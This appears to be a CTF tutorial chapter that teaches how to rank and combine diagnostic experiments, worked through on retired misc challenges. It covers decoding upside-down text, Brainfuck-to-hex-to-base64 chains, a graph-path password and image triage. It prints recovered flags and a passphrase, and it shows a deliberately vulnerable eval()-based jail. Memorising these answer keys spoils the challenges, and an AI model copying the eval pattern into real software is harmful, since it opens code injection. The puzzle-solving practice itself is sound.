> Best first move is **(a)**. It costs about half a minute, and *whatever it prints* removes at least one of your hypotheses. (d) is the tempting "direct hit", but if it prints nothing you have learned only one thing. (b) and (c) cost an hour or more and, if they fail, tell you almost nothing about *why*. The rest of the unit makes this ranking precise, and shows it holding up against real files.

---

### Intuition to Formalism (Concreteness Fading)

#### Step 1: Concrete scenario (the real artifact)

The challenge is **DownUnderCTF 2023, misc, "Welcome to DUCTF"** (archive path `ctfs/DownUnderCTF/2023/misc/Welcome_to_DUCTF/`). You receive two files:

- `README.md` (602 bytes): a paragraph of upside-down text. Its only readable hint is the English words "Try reading bottom up!"
- `welcome_to_ductf.aplusplus` (1400 bytes): the artifact.

**Reproduce the download.**

```bash
# Base image: Ubuntu 24.04.5 LTS (Debian-family). Not run on Kali; see the tool-version note below.
# Packages: curl 8.5.0, coreutils 9.4-3ubuntu6.3 (sha256sum)
B=https://raw.githubusercontent.com/sajjadium/ctf-archives/5bc289a4df1304c05effa7dfe63635511b2f5afb/ctfs
curl -s "$B/DownUnderCTF/2023/misc/Welcome_to_DUCTF/welcome_to_ductf.aplusplus" -o welcome_to_ductf.aplusplus
sha256sum welcome_to_ductf.aplusplus
```

Observed output:

```
fb952b72cdab9aa0eff53fb752b0dbf6525299d588e746c9a42658fae21fc49f  welcome_to_ductf.aplusplus
```

> [!note] Tool-version honesty  
> Every command output in this unit was observed on Ubuntu 24.04.5 LTS, which is Debian-family and uses the same package names as Debian and Kali. I did not run anything on Kali itself, so a version number on your machine may differ. Every tool used is free. The one script I wrote (`flip.py`, 20 lines) is shown in full where it is used.

**State the hypotheses.** From the artifact's *shape* (a weird extension, text that looks like a foreign alphabet, tabs at line ends), your hypothesis set per ch01.it04 is below. Each hypothesis is phrased as "the **outermost layer** between me and the flag is ___". That wording matters: it makes the hypotheses *take turns*, because only one thing can be outermost, so counting kills is clean.

| ID | Dimension | Hypothesis: the outermost layer is… |
| --- | --- | --- |
| **A** | representation | glyph substitution: ordinary text drawn in look-alike symbols |
| **B** | encoding | an ASCII-armoured encoding chain (base64, hex, and similar) |
| **C** | encoding/crypto | a cipher that needs a key |
| **D** | representation | a hidden channel in the trailing whitespace |
| **E** | semantics | readable source code in an esoteric language, so the obstacle is its *meaning* |

State and timing are already dead and cost nothing: the artifact is a static file with no service to hold state or leak latency (dimension-to-signal mapping from earlier chapters).

#### Step 2: Representational (price the tests before running any)

Now write the **experiment ranking table**. For each candidate test ask: *if the answer is YES, which hypotheses die? If NO, which die?* Then keep **the smaller of the two counts**. That number is "what I still learn if I'm unlucky."

| # | Candidate test | Novice cost (min) | Dies if YES | Dies if NO | Smaller | Smaller ÷ cost |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | `file -i`: is it UTF-8 text *with non-ASCII characters*? | 0.5 | B, C (2) | A (1) | **1** | **2.0** |
| 2 | Census of non-ASCII code points by Unicode name | 2 | B, C, E (3) | A (1) | 1 | 0.5 |
| 3 | Run a whitespace extractor (`stegsnow`) | 5 | A, B, C, E (4) | D (1) | 1 | 0.2 |
| 4 | Count trailing whitespace characters | 1 | none (0) | D (1) | **0** | 0 |
| 5 | Search the web for an interpreter of the language | 10 | none (0) | none (0) | **0** | 0 |
| 6 | Write your own interpreter / run a cracker | 60+ | none (0) | none (0) | **0** | 0 |

*Reasoning, not tool output:* the kill counts come from the hypothesis wording above, and the minutes are novice estimates. The actual CPU time of each command was under 15 ms; the cost is *human* time.

Test 3 is the "direct hit" test. If it works it kills four hypotheses at once, but if it fails it kills only D. Test 1 never wastes a run.

```mermaid
flowchart TD
    H["Hypothesis set<br/>A B C D E alive"] --> L["List candidate tests"]
    L --> P["Price each test:<br/>minutes + kills if YES + kills if NO"]
    P --> S["Score = smaller kill count / minutes"]
    S --> R["Run the highest score"]
    R --> U["Strike dead hypotheses,<br/>write the reason down"]
    U --> Q{"One hypothesis left,<br/>or flag in hand?"}
    Q -- "no" --> P
    Q -- "yes" --> F["Execute the surviving route"]
```

#### Step 3: Abstract invariant

> **Rank every candidate test by (hypotheses it is *guaranteed* to remove, whichever way it comes out) ÷ (human minutes). Run the top one. Recompute the table after every result.**
>
> Tie-break: if two tests remove the same guaranteed number, the cheaper goes first. If those tie too, run the one whose *better* outcome kills more.

---

### Worked Example: running the table on the real artifact

Alive: A, B, C, D, E. Top of the table is test 1.

#### Round 1: `file -i` (0.5 min)

**Trigger:** you have a file and no category. Always the first command (artifact-first triage). **Alternative rejected:** `xxd | head` shows the same encoding facts but costs you reading hex. `file` already did that reading for you.

```bash
# Base image: Ubuntu 24.04.5 LTS | Package: file 1:5.45-3build1
file -i welcome_to_ductf.aplusplus
```

Observed output:

```
welcome_to_ductf.aplusplus: text/plain; charset=utf-8
```

`charset=utf-8` (not `us-ascii`) means there are bytes above 127. ASCII-armoured encodings (B) never contain those, and ciphers (C) produce either raw binary (`data`) or plain letters. **B and C die.** Alive: A, D, E.

#### Round 2: recompute the table (alive A, D, E)

| Candidate | Cost | Dies if YES | Dies if NO | Smaller ÷ cost |
| --- | --- | --- | --- | --- |
| Census of non-ASCII code points by name | 2 | E (1) | A (1) | **0.5** |
| `stegsnow` | 5 | A, E (2) | D (1) | 0.2 |
| Count trailing whitespace | 1 | none | D (1) | 0 |

The census wins. **Alternative rejected:** `stegsnow`, because it risks a five-minute install for a one-hypothesis worst case.

```bash
# Base image: Ubuntu 24.04.5 LTS | Package: Python 3.12.3 (standard library only)
python3 - <<'EOF'
import collections, unicodedata
s = open('welcome_to_ductf.aplusplus', encoding='utf-8').read()
c = collections.Counter(ch for ch in s if ord(ch) > 127)
print("distinct non-ASCII code points:", len(c), "| non-ASCII chars:", sum(c.values()), "| total chars:", len(s))
for ch, k in sorted(c.items(), key=lambda x: ord(x[0])):
    print(f"U+{ord(ch):04X} {ch} x{k:<3} {unicodedata.name(ch,'?')}")
EOF
```

Observed output (abridged to the rows that carry the signal; the full run printed 31 rows):

```
distinct non-ASCII code points: 31 | non-ASCII chars: 399 | total chars: 879
U+018E Ǝ x37  LATIN CAPITAL LETTER REVERSED E
U+01DD ǝ x25  LATIN SMALL LETTER TURNED E
U+0250 ɐ x20  LATIN SMALL LETTER TURNED A
U+0265 ɥ x16  LATIN SMALL LETTER TURNED H
U+0279 ɹ x28  LATIN SMALL LETTER TURNED R
U+0287 ʇ x19  LATIN SMALL LETTER TURNED T
U+029E ʞ x21  LATIN SMALL LETTER TURNED K
U+2132 Ⅎ x18  TURNED CAPITAL F
U+2200 ∀ x28  FOR ALL
U+2534 ┴ x29  BOX DRAWINGS LIGHT UP AND HORIZONTAL
```

This is a **charset signature**: 399 of 879 characters are non-ASCII, and the names are overwhelmingly *TURNED* and *REVERSED* Latin letters. That is a look-alike alphabet where each glyph stands in for a rotated English letter (`∀` for A, `┴` for T), not a language with its own syntax. So **E dies** (it would be readable source without a decoding layer). Alive: A, D.

#### Round 3: recompute again (alive A, D)

| Candidate | Cost | Dies if YES | Dies if NO | Smaller ÷ cost |
| --- | --- | --- | --- | --- |
| Decode **one short line** by hand using the census names | 2 | D (1) | A (1) | **0.5** |
| `stegsnow` | 5 | A (1) | D (1) | 0.2 |
| Write the full decoder first | 10 | D (1) | A (1) | 0.1 |
| Count trailing whitespace | 1 | none | D (1) | 0 |

Decoding one line is cheaper than building the full decoder and kills the same number. The file's shortest *readable* line is its first one. Rotating text 180° means **reverse the order of the characters, then swap each glyph for its look-alike**.

```bash
# flip.py: own code, 20 lines, free. Rotates each line 180 degrees: reverse characters, swap glyphs.
cat > flip.py <<'EOF'
import sys
pairs = {
 '¡':'!','¿':'?','ƃ':'g','Ɔ':'C','Ǝ':'E','Ɛ':'3','Ɩ':'1','ǝ':'e','ɐ':'a','ɔ':'c','ɟ':'f',
 'ɥ':'h','ɯ':'m','ɹ':'r','ɾ':'j','ʇ':'t','ʍ':'w','ʎ':'y','ʞ':'k','˥':'L','Λ':'V','ϛ':'5',
 'Ԁ':'P','פ':'G','ᴉ':'i','„':'"','Ⅎ':'F','⅄':'Y','∀':'A','∩':'U','┴':'T',
 'q':'b','b':'q','p':'d','d':'p','n':'u','u':'n','M':'W','W':'M',
 '<':'>','>':'<','(':')',')':'(',',':"'","'":',',
}
src = open(sys.argv[1], encoding='utf-8').read().split('\n')
for line in reversed(src):                        # read bottom-up (the README's hint)
    print(''.join(pairs.get(ch, ch) for ch in reversed(line)).rstrip())
EOF
printf '¡***Ɔ SɹƎƎHƆ\n' | python3 flip.py /dev/stdin
```

Observed output:

```
CHEErS C***!
```

(`***` is the artifact's own text, with an expletive masked by the file's author.) Readable English. **D dies as the outermost layer; A is confirmed.** You are at 4.5 minutes with zero wrong turns so far.

#### Round 4: execute the surviving route, then hit the meaning layer

Run the decoder on the whole file (`python3 flip.py welcome_to_ductf.aplusplus`). Observed output (abridged; one expletive masked by me):

```
THE HArD YAkkA FOr PrINT_FLAG IS () <
  GIMME "YEAH MATE!, LETS PrINT THE FLAG";
  HitTheSack(5000);
  I rECkON ME_bbQ = 1;
  I rECkON YA_FLAG = "CTFDU{YaFlagAin'tHereMate!}";
  YA rECkON ME_bbQ == 1 ? <
    GIMME YA_FLAG;
  >
  HitTheSack(5000);
>
I rECkON GLAF = "DUCTF{";
THE HArD YAkkA FOr THE_CTF IS () <
	GIMME "Fetch'n the flag for ya mate!";
    I rECkON HappyHour = "1ts-5oCl0ck_5om3wh3rE";
	I rECkON I'LL HAVE A WALkAbOUT UNTIL (YEAH, NAH!) <
	    GIMME "Where the flamin' galah is ya flag...";
		HitTheSack(1000);
		YA rECkON ChuckSomeDice(0, 9) == 0 ? MATE F*** THIS;
	>
	GIMME GLAF + HappyHour + STrEWTH;
>
THE_CTF();
```

Now a *new* hypothesis round starts on the decoded text, and the semantics dimension is the live one: the decoded file is a tiny program in a joke "Aussie" language (it uses `GIMME` where C++ would print). It contains a flag-shaped string in `PrINT_FLAG`, but is that function ever called? The cheapest possible test is a text search (about 10 seconds):

```bash
# Base image: Ubuntu 24.04.5 LTS | Package: grep (GNU, from the base image)
python3 flip.py welcome_to_ductf.aplusplus > decoded.txt
grep -n 'PrINT_FLAG' decoded.txt
```

Observed output:

```
8:THE HArD YAkkA FOr PrINT_FLAG IS () <
```

**One hit, and it is the definition.** Nothing ever calls it, so `CTFDU{YaFlagAin'tHereMate!}` is a decoy. The only line that runs is `THE_CTF();`, which loops until a dice roll hits 0, then prints `GLAF + HappyHour + STrEWTH`: `DUCTF{` + `1ts-5oCl0ck_5om3wh3rE` + `}`.

**Interpreter-substitution check.** The decoded program has 2 functions and 1 loop. Hand-tracing took less time than finding an interpreter would have, so the interpreter hunt (test 5/6 from the table) stayed unspent.

> [!warning] Flag status  
> The assembled string is `DUCTF{1ts-5oCl0ck_5om3wh3rE}`. **[Unverified]** against the official scoreboard: I found no independent writeup for this specific file. The glyph `ɹ` is ambiguous (lowercase `r` or capital `R`), so the case of the final `r` is uncertain.

**Timebox for a novice: 15 minutes for the whole procedure.**  
**Stop and re-triage if:** after three rounds you still have more than one hypothesis alive, or 15 minutes pass with no hypothesis struck. Go back to the artifact checklist (`file`, hex head, charset census) and rewrite the hypothesis set from fresh evidence.

---

### First-Principles Mechanism & Misconceptions

#### Why the ratio works

Each test is a *question with two possible answers*. A hypothesis list shrinks fastest when each answer splits the list. A test whose YES answer would be spectacular but whose NO answer teaches nothing is a **bet**, not an experiment. Taking the smaller of the two kill counts prices in the bad luck. Dividing by minutes prices in your finite hours. Together that is the cost-vs-elimination tradeoff: it is the same counting game as ch00.it03, with a price tag per move.

**Boundary conditions.**

- "Dies" is informal: it means *moved to the bottom, reason written down*. Round 1 killed B and C by *charset evidence*, not by proof.
- Recompute the table after every result. Costs and kill counts change when the alive set changes, as Rounds 2 and 3 showed.
- Hypotheses in a *single layer* are mutually exclusive only because we phrased them as "outermost layer." If you phrase them differently, recount your kills.

#### Misconception 1: "Run the test most likely to work"

> [!question] Predict  
> In Round 3, `stegsnow` would also have worked if D were true, and D looked plausible (21 lines end in tabs). Why not run it first?

> [!check]- Answer & Why  
> **Refute.** `stegsnow`'s *smaller* kill count is 1 and its cost is 5 minutes, so it scores 0.2. The one-line decode scored 0.5 with the *same* guaranteed kills. Likelihood tells you which answer you *expect*; it does not change what a *wrong* guess costs you. **Repair:** rank by guaranteed kills per minute, and use likelihood only to break exact ties.

#### Misconception 2: "Slow tools are more thorough, so run them early"

> [!question] Predict  
> You could run a password cracker for an hour on the whole file "to be safe." What is its smaller kill count?

> [!check]- Answer & Why  
> **Zero.** If it fails you cannot tell whether the file is not encrypted or the wordlist was weak, so no hypothesis dies. Thoroughness is only valuable when each run *changes the list*. **Repair:** put slow tools at the bottom of the table. They run only when every cheap test is spent.

#### The failed path (hypothesis D, whitespace channel)

**Why it was tempting:** 21 of the 41 lines end in tabs or spaces, which looks deliberate in an otherwise strange file. **The evidence that kills it:** trailing whitespace is **45 characters on 21 lines**, and in the *decoded* program the leading whitespace is also **45 characters** (whitespace-only lines counted). It is the program's own indentation, rotated to the other end of each line by the 180° flip. Look at the lines in the decoded output above: nested blocks (`<` … `>`) are indented one level deeper than their parents. A hidden channel would not line up with block nesting. **The misconception it corrects:** "the odd detail is the signal." Odd details are cheap to notice and cheap to test, and in this file one of them was just indentation.

> [!question] Faded Example  
> Same challenge, same Round 1, but suppose `file -i` had printed `charset=us-ascii`. Using the Round-1 table row, which hypothesis dies, and which test would you run next?

> [!check]- Answer & Why  
> **A dies**: glyph substitution needs non-ASCII characters. Alive: B, C, D, E. Then recompute: counting trailing whitespace (1 min) would kill D if there were none, but a test that kills nothing when it says YES scores 0. A better next test is usually a quick look at the *alphabet* (is it only hex digits? only `+-<>[].`?) because that splits B, C, E at once. The second contrasting case shows exactly that.

---

### Contrasting Cases

Three artifacts, three different answers to "what do I run first?"

|  | **Case 1: DUCTF 2023 Welcome** | **Case 2: BuckeyeCTF 2025 Mind_Boggle** | **Non-example: BYUCTF 2023 Leet_1** |
| --- | --- | --- | --- |
| Archive path | `ctfs/DownUnderCTF/2023/misc/Welcome_to_DUCTF/` | `ctfs/BuckeyeCTF/2025/misc/Mind_Boggle/mystery.txt` | `ctfs/BYUCTF/2023/jail/Leet_1/` |
| First look | `file -i` → UTF-8 with non-ASCII | `file -i` → `us-ascii` | source file is readable Python |
| Cheapest high-elimination test | code point census (names say TURNED/REVERSED) | 7-symbol alphabet census | none needed; **one hypothesis alive** |
| What it killed | B, C, E | glyph and cipher hypotheses | n/a |
| Decisive step | 180° rotate, then read | feed to an off-the-shelf interpreter | read the source (30 s) |
| Decoy / trap | uncalled `PrINT_FLAG` with a fake flag | none; layers of encoding instead | none |

#### Case 2 in full (shows the same table on a different dimension)

```bash
# Base image: Ubuntu 24.04.5 LTS | Package: file 1:5.45-3build1
file -i mystery.txt
# Census of characters, one per line, counted | Package: coreutils 9.4-3ubuntu6.3
fold -w1 mystery.txt | sort | uniq -c | sort -rn
```

Observed output:

```
mystery.txt: text/plain; charset=us-ascii
    233 -
    221 +
    120 .
     33 >
     15 ]
     15 [
     15 <
```

Seven distinct characters, all from Brainfuck's eight-symbol set (`+-<>[].,`) with `,` unused. That is a **restricted-alphabet syntax fingerprint**: an alphabet this narrow does not come from base64 (64 symbols) or from a cipher (unstructured bytes). **Interpreter-substitution strategy:** do not write your own; install one.

```bash
# Base image: Ubuntu 24.04.5 LTS | Package: beef 1.2.0-2build2 (apt, universe)
apt-get install -y beef
beef mystery.txt
```

Observed output (120 characters, the layer-1 result):

```
596D4E305A6E7430636A467762444E664E30677A583277306557565363313955636A467762444E66644768465830567559334A35554851784D453539
```

That output uses only `0-9`, `A`, `D`, `E`: a hex alphabet. Peel the next two layers (a **nested-encoding chain**):

```bash
# Package: xxd 2:9.1.0016-1ubuntu7.20, base64 from coreutils 9.4
beef mystery.txt | xxd -r -p            # hex -> bytes
beef mystery.txt | xxd -r -p | base64 -d
```

Observed output:

```
YmN0Znt0cjFwbDNfN0gzX2w0eWVSc19UcjFwbDNfdGhFX0VuY3J5UHQxME59
bctf{tr1pl3_7H3_l4yeRs_Tr1pl3_thE_EncryPt10N}
```

Chain: Brainfuck → hex → base64 → flag. **[Unverified]** against the official scoreboard (retired).

**Timebox for a novice: 10 minutes.** **Stop and re-triage if:** the interpreter prints nothing or prints non-hex garbage. That means the fingerprint matched a *different* language in the same family, so recheck the alphabet against the language list.

#### Non-example: when the table is not needed

```
# README.md of BYUCTF 2023 jail/Leet_1:
Easy
Just make 1337
```

```python
# leet1.py (observed contents)
import re
FLAG = open('flag.txt').read()
inp = input('> ')
if re.search(r'\d', inp) or eval(inp) != 1337:
    print('Nope')
else:
    print(FLAG)
```

This *looks* like a Misc puzzle, but the source names its own mechanism: a restricted-eval check that forbids digits. The artifact leaves one hypothesis alive (a jail from CTF06), so there is nothing to rank. **The table is for when two or more hypotheses survive triage.** Running it here would be pure overhead.

---

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> State the scoring rule for ranking tests in your own words, including what "smaller" refers to and why you divide by minutes.

> [!check]- Answer & Why  
> For each test, count the hypotheses that die if the answer is YES and if it is NO; take the **smaller** count (what you still learn when luck is bad), then divide by the human minutes it costs. Run the highest score. Dividing by minutes stops an expensive test from winning just because its payoff is large.

> [!question] 2. Discrimination  
> Two candidate tests on a five-hypothesis list: **P** costs 1 minute and kills 2 if YES, 2 if NO. **Q** costs 1 minute and kills 4 if YES, 0 if NO. Which first, and what does this say about "most likely to work"?

> [!check]- Answer & Why  
> **P.** Its smaller count is 2; Q's is 0. Q is a bet: spectacular if right, silent if wrong. Even if you believe Q will probably succeed, P still removes at least two hypotheses on every outcome.

> [!question] 3. Novel transfer  
> You receive a 400-byte file. `file -i` says `us-ascii`, and a character census shows only `0123456789abcdef` plus newlines (and a final line of 40 hex characters). List three hypotheses, rank two candidate tests with minutes and kill counts, and name your first test.

> [!check]- Answer & Why  
> Reasonable set: **(1)** hex of raw bytes (an encoding), **(2)** hex of a hash/digest or key material (the 40-char line suggests SHA-1-sized), **(3)** hex-as-another-esoteric-layer. First test: `xxd -r -p file | file -` (about 0.5 min): if the decoded bytes carry a magic signature (PNG, gzip, ELF), hypothesis 1 wins immediately; if the output is `data` with high entropy, hypothesis 1 (as a container) weakens. Either outcome moves the list. Pairing it against "try cracking the 40-char line" (hash cracking, 30+ min, smaller count 0) shows the same ranking logic. Your numbers may differ; the *ordering* should match.

> [!question] 4. Spiral link (ch00.it03 + ch01.it04)  
> In Round 4 of the DUCTF example the hypothesis set was *rebuilt* on the decoded text. Name which dimension (representation, encoding, state, timing, semantics) the new set lived in, and name the one cheap test that killed the "the flag function runs" hypothesis.

> [!check]- Answer & Why  
> **Semantics.** After the representation layer was peeled, the live question was what the program *does*. `grep -n 'PrINT_FLAG'` returned a single hit (the definition), killing "the visible flag function runs" in ten seconds. This is the same elimination counting game from ch00.it03, applied to a new layer.

---

### Retention Anchors

**Primitives**

- **Experiment ranking table**: write candidates, minutes, kills-if-YES, kills-if-NO *before* running anything.
- **Score** = (smaller of the two kill counts) ÷ (human minutes).
- **Cheapest-first** applies when kill counts tie; the cheaper test goes first.

**Causal edges**

- A test that kills nothing on one outcome scores zero, however likely its other outcome is.
- Recomputing the table after each result is what makes the next choice correct; costs and payoffs change as the alive set shrinks.
- Cheap triage outputs (`file -i`, charset census) are high-scoring because every outcome narrows the list.

**Refuted misconceptions**

- "Run the test most likely to work" → likelihood does not protect you from a silent failure.
- "Slow tools are thorough, so run them early" → slow tools that cannot kill a hypothesis on failure belong at the bottom.
- "The odd-looking detail is the signal" → 45 trailing whitespace characters were just rotated indentation.

**Open edge.** Here each experiment was a *separate command*. The next unit looks at designing a single experiment that kills several hypotheses at once.

## Designing a Single Experiment That Kills Multiple Hypotheses at Once

## Designing a Single Experiment That Kills Multiple Hypotheses at Once

### Advance Organizer

**Goal.** Given a challenge that fits no known category, write down a short list of structural guesses, then build **one** test whose possible results each eliminate a different part of that list.

**Where this applies.** You have a pile of files, no category label, and several plausible explanations. You are about to run one experiment per explanation, and that is the habit this unit breaks.

**Prerequisite refresher (ch05.it01).** You ranked experiments by how many hypotheses each could eliminate per minute of cost, cheapest first. This unit changes the question from "which single test is best?" to "can I assemble one test that is better than any single-purpose one?"

**Two new terms.**

- **Compound discriminating test:** one run (a script or short command chain) that produces several separate measurements, each aimed at a different hypothesis.
- **Overlapping-signal design:** choosing measurements so that one output line is read by more than one hypothesis, and each possible value of that line means something different to each of them.

**Realistic budget for a novice, whole procedure:** about 20 minutes (5 reading artifacts, 10 writing the script, 5 reading output).

**Stop and rebuild the hypothesis list if** the output fits no row of your outcome table, or if every hypothesis survives. Do not run a fifth experiment on a list that has just been shown wrong.

**Lab setup (all outputs below were observed in this environment).**

```bash
# Base image: Ubuntu 24.04.5 LTS (Debian family; the same commands work on Kali). Python 3.12.3.
# Free tools only; nothing licensed.
git clone --depth 1 --filter=blob:none --sparse https://github.com/sajjadium/ctf-archives.git
cd ctf-archives
git sparse-checkout add ctfs/TJCTF/2024/misc/roundabout ctfs/TJCTF/2024/misc/puzzling ctfs/TJCTF/2024/misc/trip
pip install pyrage==1.4.0 --break-system-packages   # observed: pyrage 1.4.0 (Kali: use a venv)
# Pillow 13.0.0.post1 and numpy 2.5.4 were already installed
```

All three challenges are retired TJCTF 2024 Misc problems, publicly archived in the `ctf-archives` repository.

> [!question] Entry Prediction  
> The "roundabout" challenge ships four files: `secret.txt`, `hint.txt`, `amontillado.txt` (a short story) and `enc.py`. Ignore `enc.py` for now. You have four guesses:  
> **A**: `secret.txt` must be brute-forced. **B**: `hint.txt` is a graph that encodes the password. **C**: the letters in `hint.txt`, read in file order, are the password. **D**: `amontillado.txt` hides a message.  
> How many separate experiments does a "one test per hypothesis" plan need, and how many do you think a well-built plan needs?

> [!check]- Answer & Why  
> The naive plan needs four runs. A well-built plan needs **one** script that reads all three data files and prints a handful of numbers: the header of `secret.txt`, the shape of `hint.txt`, and a word-segmentation check on its letters. Each hypothesis predicts a different printout, so one run sorts them. The next section builds that script and shows what it printed.

---

### Conceptual Why + Worked Example

**Why one test can do the work of several.** A hypothesis is only a prediction about what you will see. Two different hypotheses usually predict different things about the *same* file, so if you look at that file in a way that exposes both predictions, a single look separates them. Writing one test per hypothesis wastes the fact that artifacts are rich: reading `hint.txt` once costs the same whether you ask one question of it or four.

**Why a "failed" result is still progress.** A test is judged by how many hypotheses its outcomes can remove, not by whether it confirms the true one. A result that kills three guesses and confirms nothing has done more than a result that confirms one guess you already believed.

#### Step 1 — Build the hypothesis set from the dimensions

You generate the guesses from the representation / encoding / state / timing / semantics checklist rather than from intuition. Here is the set for roundabout, with the **measurement each one forces**.

| # | Dimension | Hypothesis | If true, you would see |
| --- | --- | --- | --- |
| A | mechanism / cost | `secret.txt` is brute-forceable | cheap-to-attempt cipher, short key space |
| B | representation | `hint.txt` is a graph whose edges order the letters | every edge endpoint is a node id; edge count larger than a bare chain |
| C | encoding | file-order letters of `hint.txt` spell the password | the letter string splits into dictionary words |
| D | semantics | `amontillado.txt` carries hidden content | non-ASCII bytes, odd characters |

**Decision and alternatives rejected.** The artifact that triggers this plan is the file list itself: `file *` reports `secret.txt` as `age encrypted file, scrypt recipient (N=2**19)`, so you already know it is not a classical cipher (**rejected:** treating it as XOR or a stream cipher; the magic text `age-encryption.org/v1` is a recognizable header). You also *reject* one test per row, because rows A, B, C and D can all be read off three files you will open anyway.

#### Step 2 — Write the compound test

```python
# triage_roundabout.py  (run inside ctfs/TJCTF/2024/misc/roundabout)
import re, collections, hashlib, time, statistics
raw = open("secret.txt","rb").read()
print("secret.txt header:\n" + raw.split(b"\n---")[0].decode())
nodes, edges = {}, []
for ln in open("hint.txt").read().splitlines():
    m = re.fullmatch(r"(\d+) \[(.)\];", ln)
    if m: nodes[int(m[1])] = m[2]; continue
    m = re.fullmatch(r"(\d+) -- (\d+);", ln)
    if m: edges.append((int(m[1]), int(m[2]))); continue
    print("UNPARSED:", ln)
n, m = len(nodes), len(edges)
print(f"nodes={n} edges={m} edges/nodes={m/n:.2f}")
print("all edge endpoints are node ids:", all(a in nodes and b in nodes for a,b in edges))
deg = collections.Counter()
for a,b in edges: deg[a]+=1; deg[b]+=1
print("degree min/median/max:", min(deg.values()), statistics.median(deg.values()), max(deg.values()))
print("letters in file order:", "".join(nodes.values()))
t = open("amontillado.txt","rb").read()
print("amontillado.txt non-ASCII bytes:", sum(c>127 for c in t))
t0=time.time(); hashlib.scrypt(b"guess", salt=b"x"*16, n=2**19, r=8, p=1, maxmem=2**30, dklen=32)
print(f"one scrypt(N=2**19,r=8,p=1) call: {time.time()-t0:.2f}s")
```

**Observed output (Ubuntu 24.04.5, Python 3.12.3):**

```text
secret.txt header:
age-encryption.org/v1
-> scrypt OkaTq3dYKzFWzpqRDWVcJg 19
8NHCeQJa4IWMxQ3Qk+2pJ6AVTnKaev4aIDjYECRIv9k
nodes=50 edges=199 edges/nodes=3.98
all edge endpoints are node ids: True
degree min/median/max: 4 8.0 14
letters in file order: gnenutionsdmafrnrrqderlsfiipatopnleecdtreiuiedgfna
amontillado.txt non-ASCII bytes: 0
one scrypt(N=2**19,r=8,p=1) call: 1.44s
```

The script mixes five measurements, and some outputs are read by more than one hypothesis. That is the overlapping-signal design. The line `-> scrypt ... 19` speaks to A (it names the cost setting), and the 1.44 s timing converts it into a number.

#### Step 3 — Read the outcome table

| Output line | A: brute-force | B: graph | C: file-order text | D: hidden in story |
| --- | --- | --- | --- | --- |
| `-> scrypt ... 19` and 1.44 s per guess | **killed** | — | — | — |
| endpoints all node ids; `edges/nodes` ≈ 4 | — | **supported** | — | — |
| file-order letters (checked below) | — | — | **killed** | — |
| 0 non-ASCII bytes | — | — | — | weakened (not killed) |

**Why A dies.** Even a guess of just two words from the story's 797 distinct words is $797^2 = 635{,}209$ attempts, and $635{,}209 \times 1.44\text{ s} \approx 10.6$ days. A 50-letter password is far longer than two words. Each added word multiplies the work by 797, which is about $\log_2 797 \approx 9.6$ more bits of search.

**Why C dies (the wrong hypothesis for this unit).** `gnenutionsdmafrnrrqder...` does not segment into dictionary words. A segmentation check over the story's words returned `False` for the file-order string. This corrects the misconception that "the data is stored in the order you read it": the file order was shuffled on purpose, and the ids are the only ordering information.

**Why D is only weakened.** Zero non-ASCII bytes rules out invisible Unicode tricks, but not an acrostic or a word-choice code. Honest accounting: D stays on the list as unlikely until something uses the story, and the next step shows what it actually does.

#### Step 4 — Spend the surviving signal

Edge count: $m = 199 = 49 + 150 = (n-1) + 3n$. That matches a chain of 49 true links plus $3n$ random decoy edges. This is [Inference] from the numbers alone, and the generator confirms it: `enc.py` appends `len(password) * 3` random edges. The task becomes "find the path through all 50 letters that spells dictionary words," which is what the story is for.

```text
```

```mermaid
flowchart TD
  T["one triage script on three files"] --> O1["header: age + scrypt 2**19, 1.44 s per guess"]
  T --> O2["hint.txt: ids all valid, edges about 4x nodes"]
  T --> O3["file-order letters: no word split"]
  T --> O4["story: 0 non-ASCII bytes"]
  O1 -->|kills| A["A brute-force"]
  O2 -->|supports| B["B graph encodes order"]
  O3 -->|kills| C["C file order is the text"]
  O4 -->|weakens| D["D hidden in story"]
  B --> N["next: path search that must spell dictionary words"]
```

**Resolution (verifiable, 3.5 s).** A depth-first search over the edges, pruned so that every prefix of letters can still be split into story words, found a full path. (The edge `u -- v` in the file is written as a step from `v` to `u`; the generator flips every pair, which you can check in `enc.py`.)

```python
# decrypt step (pyrage 1.4.0), password from the path search
from pyrage import passphrase
pw = "requestingpiledunderstandrampantrecoilingfriendoff"
print(passphrase.decrypt(open("secret.txt","rb").read(), pw))
```

```text
b'tjctf{like_the_hit_indie_musical_2e8a47}'
```

One decryption took 1.13 s, which matches the 1.44 s per-guess estimate in size. The story file turned out to be exactly what the search needed: a dictionary. D's "hidden message" was not there, but its role was.

**Order you would use in a real event.** `enc.py` ships with this challenge, and reading it (2 minutes) is cheaper than writing the script. In a real run, read it first. We kept it as an answer key here so you can see how far the data alone gets you, because many Misc challenges give you no generator, and the next example has none.

---

### Faded Example

**Artifact:** `ctfs/TJCTF/2024/misc/puzzling/` contains `shuffled.png` (350×350, RGBA) and a README saying "my images are all shuffled". There is no generator. The picture looks like horizontal colored streaks.

**Hypotheses (representation dimension):**

- **H1:** all pixels were permuted globally.
- **H2:** whole rows were permuted (each row intact, row order scrambled).
- **H3:** each row was cut into equal-width pieces and the pieces were permuted.

**Compound test (all three read the same two numbers):**

```python
# triage_puzzling.py  (run inside ctfs/TJCTF/2024/misc/puzzling)
import numpy as np
from PIL import Image
a = np.asarray(Image.open("shuffled.png").convert("RGB")).astype(int)
H, W, _ = a.shape
dx = np.abs(a[:, 1:] - a[:, :-1]).mean()          # left-right neighbours
dy = np.abs(a[1:] - a[:-1]).mean()                # up-down neighbours
rng = np.random.default_rng(0)
flat = a.reshape(-1, 3).copy(); rng.shuffle(flat); b = flat.reshape(H, W, 3)
base = np.abs(b[:, 1:] - b[:, :-1]).mean()        # what a full pixel shuffle would give
prof = np.abs(a[:, 1:] - a[:, :-1]).mean(axis=(0, 2))   # diff at each x -> x+1
spikes = [int(x) for x in np.where(prof > 20)[0]]
print(f"size={W}x{H}  horizontal={dx:.1f}  vertical={dy:.1f}  full-shuffle baseline={base:.1f}")
print("columns x where diff(x -> x+1) > 20:", spikes[:12], "... total", len(spikes))
print("gaps between spikes:", sorted(set(np.diff(spikes).tolist())))
```

**Observed output:**

```text
size=350x350  horizontal=13.7  vertical=71.2  full-shuffle baseline=70.6
columns x where diff(x -> x+1) > 20: [4, 9, 14, 19, 24, 29, 34, 39, 44, 49, 54, 59] ... total 69
gaps between spikes: [5]
```

> [!question] Fill in the table (steps 1 and 2 are done for you)  
> Done for you: the script prints the left-right and up-down neighbour difference, plus the full-shuffle baseline.  
